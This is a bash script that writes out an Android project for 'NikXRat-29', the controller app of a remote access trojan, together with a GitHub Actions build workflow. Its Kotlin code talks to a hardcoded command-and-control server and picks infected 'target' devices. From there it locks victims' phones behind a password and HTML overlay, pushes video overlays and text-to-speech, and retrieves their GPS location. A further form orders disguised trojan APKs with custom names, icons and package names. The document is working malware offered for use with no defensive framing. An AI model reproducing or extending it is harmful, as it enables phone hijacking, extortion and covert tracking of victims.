#!/bin/bash
set -e

if [ ! -f logo_1.png ]; then
  if [ -f ~/storage/downloads/logo_1.png ]; then
    cp ~/storage/downloads/logo_1.png .
  else
    echo "logo_1.png gak ada"; exit 1
  fi
fi

rm -rf .github app build.gradle settings.gradle gradle.properties .gitignore
mkdir -p .github/workflows \
  app/src/main/java/com/nikoxrat/control \
  app/src/main/res/values \
  app/src/main/res/drawable
cp logo_1.png app/src/main/res/drawable/ic_launcher_custom.png

cat > .gitignore << 'EOF'
.gradle/
build/
app/build/
local.properties
sockstun/
storage/
EOF

cat > settings.gradle << 'EOF'
pluginManagement {
    repositories { google(); mavenCentral(); gradlePluginPortal() }
}
dependencyResolutionManagement {
    repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)
    repositories { google(); mavenCentral() }
}
rootProject.name = "NikXControl"
include ':app'
EOF

cat > build.gradle << 'EOF'
plugins {
    id 'com.android.application' version '8.5.2' apply false
    id 'org.jetbrains.kotlin.android' version '1.9.24' apply false
}
EOF

cat > gradle.properties << 'EOF'
android.useAndroidX=true
kotlin.code.style=official
org.gradle.jvmargs=-Xmx2048m
EOF

cat > app/build.gradle << 'EOF'
plugins {
    id 'com.android.application'
    id 'org.jetbrains.kotlin.android'
}

android {
    namespace "com.nikoxrat.control"
    compileSdk 34

    defaultConfig {
        applicationId "com.nikoxrat.control"
        minSdk 24
        targetSdk 34
        versionCode 1
        versionName "1.0"
    }

    buildTypes {
        release {
            minifyEnabled false
            signingConfig signingConfigs.debug
        }
    }
    compileOptions {
        sourceCompatibility JavaVersion.VERSION_17
        targetCompatibility JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = '17' }
}

dependencies {
    implementation 'androidx.core:core-ktx:1.13.1'
    implementation 'androidx.appcompat:appcompat:1.7.0'
    implementation 'com.squareup.okhttp3:okhttp:4.12.0'
}
EOF

cat > app/src/main/AndroidManifest.xml << 'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>

    <application
        android:label="@string/app_name"
        android:icon="@drawable/ic_launcher_custom"
        android:usesCleartextTraffic="true"
        android:theme="@style/Theme.AppCompat.Light.NoActionBar">
        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
    </application>
</manifest>
EOF

cat > app/src/main/res/values/strings.xml << 'EOF'
<resources>
    <string name="app_name">NikXRat-29</string>
</resources>
EOF

cat > app/src/main/java/com/nikoxrat/control/Cfg.kt << 'EOF'
package com.nikoxrat.control

object Cfg {
    const val RAT_KEY = "niko233834_zyx29"
    const val C2_URL = "https://link-nextgo.web.id/rat/api.php"
    const val BUILD_URL = "https://link-nextgo.web.id/rat/build.php"
}
EOF

cat > app/src/main/java/com/nikoxrat/control/MainActivity.kt << 'EOF'
package com.nikoxrat.control

import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import okhttp3.*
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {
    private val client = OkHttpClient.Builder().connectTimeout(15, TimeUnit.SECONDS).build()
    private val devices = mutableListOf<JSONObject>()
    private lateinit var targetSpinner: Spinner

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        buildUi()
        loadDevices()
    }

    private fun buildUi() {
        val scroll = ScrollView(this)
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(40, 40, 40, 40)
            setBackgroundColor(0xFF0B0B12.toInt())
        }
        root.addView(TextView(this).apply {
            text = "[ RAT BY NIKO PROJECT-29 ]\nNikoOffiaciall SR ||"
            textSize = 16f
            setTextColor(0xFFFFC93C.toInt())
            setTypeface(null, android.graphics.Typeface.BOLD)
            setPadding(0, 20, 0, 30)
        })
        root.addView(TextView(this).apply { text = "TARGET DEVICE"; setTextColor(0xFF8A8AA0.toInt()); textSize = 11f })
        targetSpinner = Spinner(this)
        root.addView(targetSpinner)

        section(root, "Lock HP", "Password unlock", "HTML overlay (opsional)") { t, v1, v2 ->
            sendCmd(t, "lock", v2, mapOf("pass" to v1))
        }
        section(root, "Video Overlay On", "URL video mp4", "") { t, v1, _ ->
            sendCmd(t, "overlay_on", v1)
        }
        action(root, "Video Overlay Off") { t -> sendCmd(t, "overlay_off", "") }
        section(root, "Suara TTS", "Teks", "") { t, v1, _ -> sendCmd(t, "tts", v1) }
        action(root, "GPS Target") { t -> fetchGps(t) }
        buildAutoMod(root)

        scroll.addView(root)
        setContentView(scroll)
    }

    private fun section(parent: LinearLayout, title: String, h1: String, h2: String,
                         onGo: (String, String, String) -> Unit) {
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(24, 24, 24, 24)
            setBackgroundColor(0xFF151522.toInt())
        }
        card.addView(TextView(this).apply { text = title; setTextColor(0xFFFFC93C.toInt()); textSize = 14f; setTypeface(null, android.graphics.Typeface.BOLD) })
        val in1 = EditText(this).apply { hint = h1; setTextColor(0xFFFFFFFF.toInt()) }
        val in2 = EditText(this).apply { hint = h2; setTextColor(0xFFFFFFFF.toInt()) }
        card.addView(in1)
        if (h2.isNotEmpty()) card.addView(in2)
        card.addView(Button(this).apply {
            text = "PAYLOAD"
            setOnClickListener { onGo(currentTarget(), in1.text.toString(), in2.text.toString()) }
        })
        val lp = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT)
        lp.setMargins(0, 0, 0, 20)
        parent.addView(card, lp)
    }

    private fun action(parent: LinearLayout, title: String, onGo: (String) -> Unit) {
        parent.addView(Button(this).apply {
            text = title
            setOnClickListener { onGo(currentTarget()) }
        })
    }

    private fun buildAutoMod(parent: LinearLayout) {
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(24, 24, 24, 24)
            setBackgroundColor(0xFF151522.toInt())
        }
        card.addView(TextView(this).apply { text = "Auto Modifikasi — Build APK Target"; setTextColor(0xFFFFC93C.toInt()); textSize = 14f; setTypeface(null, android.graphics.Typeface.BOLD) })
        val name = EditText(this).apply { hint = "Nama Aplikasi"; setTextColor(0xFFFFFFFF.toInt()) }
        val url = EditText(this).apply { hint = "WebView URL"; setTextColor(0xFFFFFFFF.toInt()) }
        val pkg = EditText(this).apply { hint = "Package Name"; setTextColor(0xFFFFFFFF.toInt()) }
        val icon = EditText(this).apply { hint = "Icon base64 (opsional)"; setTextColor(0xFFFFFFFF.toInt()) }
        card.addView(name); card.addView(url); card.addView(pkg); card.addView(icon)
        card.addView(Button(this).apply {
            text = "PAYLOAD (BUILD)"
            setOnClickListener { triggerBuild(name.text.toString(), url.text.toString(), pkg.text.toString(), icon.text.toString()) }
        })
        val lp = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT)
        lp.setMargins(0, 0, 0, 20)
        parent.addView(card, lp)
    }

    private fun currentTarget(): String {
        val item = targetSpinner.selectedItem?.toString() ?: return ""
        return item.substringBefore(" · ").trim()
    }

    private fun loadDevices() {
        val body = FormBody.Builder().add("act", "devices").add("key", Cfg.RAT_KEY).build()
        val req = Request.Builder().url(Cfg.C2_URL).post(body).build()
        Thread {
            try {
                val resp = client.newCall(req).execute().body?.string() ?: return@Thread
                val arr = JSONObject(resp).optJSONArray("devices") ?: return@Thread
                val items = mutableListOf<String>()
                devices.clear()
                for (i in 0 until arr.length()) {
                    val d = arr.getJSONObject(i)
                    devices.add(d)
                    items.add("${d.optString("id")} · ${d.optString("name")} ${if (d.optBoolean("online")) "🟢" else "🔴"}")
                }
                runOnUiThread {
                    targetSpinner.adapter = ArrayAdapter(this, android.R.layout.simple_spinner_dropdown_item, items)
                }
            } catch (_: Exception) {}
        }.start()
    }

    private fun sendCmd(target: String, type: String, payload: String, extra: Map<String, String> = emptyMap()) {
        if (target.isEmpty()) { toast("Pilih target dulu"); return }
        val b = FormBody.Builder()
            .add("act", "send_cmd").add("key", Cfg.RAT_KEY)
            .add("target", target).add("type", type).add("payload", payload)
        extra.forEach { (k, v) -> b.add(k, v) }
        val req = Request.Builder().url(Cfg.C2_URL).post(b.build()).build()
        Thread {
            try {
                val r = client.newCall(req).execute().body?.string()
                runOnUiThread { toast(if (r?.contains("\"ok\":true") == true) "Terkirim" else "Gagal: $r") }
            } catch (e: Exception) { runOnUiThread { toast("Err: ${e.message}") } }
        }.start()
    }

    private fun fetchGps(target: String) {
        val body = FormBody.Builder().add("act", "devices").add("key", Cfg.RAT_KEY).build()
        val req = Request.Builder().url(Cfg.C2_URL).post(body).build()
        Thread {
            try {
                val resp = client.newCall(req).execute().body?.string() ?: return@Thread
                val arr = JSONObject(resp).optJSONArray("devices")
                var found: JSONObject? = null
                for (i in 0 until (arr?.length() ?: 0)) {
                    val d = arr!!.getJSONObject(i)
                    if (d.optString("id") == target) { found = d; break }
                }
                val gps = found?.optJSONObject("gps")
                runOnUiThread {
                    if (gps != null) {
                        val lat = gps.optString("lat"); val lon = gps.optString("lon")
                        toast("📍 $lat, $lon")
                        startActivity(Intent(Intent.ACTION_VIEW, Uri.parse("https://maps.google.com/?q=$lat,$lon")))
                    } else toast("Belum ada GPS")
                }
            } catch (e: Exception) { runOnUiThread { toast("Err: ${e.message}") } }
        }.start()
    }

    private fun triggerBuild(name: String, url: String, pkg: String, iconB64: String) {
        val b = FormBody.Builder()
            .add("name", name).add("url", url).add("pkg", pkg)
            .add("target", currentTarget()).add("icon_b64", iconB64)
        val req = Request.Builder().url(Cfg.BUILD_URL).post(b.build()).build()
        Thread {
            try {
                val r = client.newCall(req).execute().body?.string()
                runOnUiThread { toast(if (r?.contains("\"ok\":true") == true) "Build dimulai, cek GitHub Actions" else "Gagal: $r") }
            } catch (e: Exception) { runOnUiThread { toast("Err: ${e.message}") } }
        }.start()
    }

    private fun toast(msg: String) { Toast.makeText(this, msg, Toast.LENGTH_LONG).show() }
}
EOF

cat > .github/workflows/controller.yml << 'EOF'
name: Build Controller
on: [push, workflow_dispatch]

permissions:
  contents: write

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with:
          distribution: temurin
          java-version: 17
      - uses: gradle/actions/setup-gradle@v3
        with:
          gradle-version: 8.7
      - run: gradle assembleRelease --no-daemon
      - uses: actions/upload-artifact@v4
        with:
          name: NikXControl
          path: app/build/outputs/apk/release/*.apk
      - uses: softprops/action-gh-release@v2
        with:
          tag_name: ctrl-${{ github.run_number }}
          files: app/build/outputs/apk/release/*.apk
        env:
          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
EOF

echo "== file controller beres =="
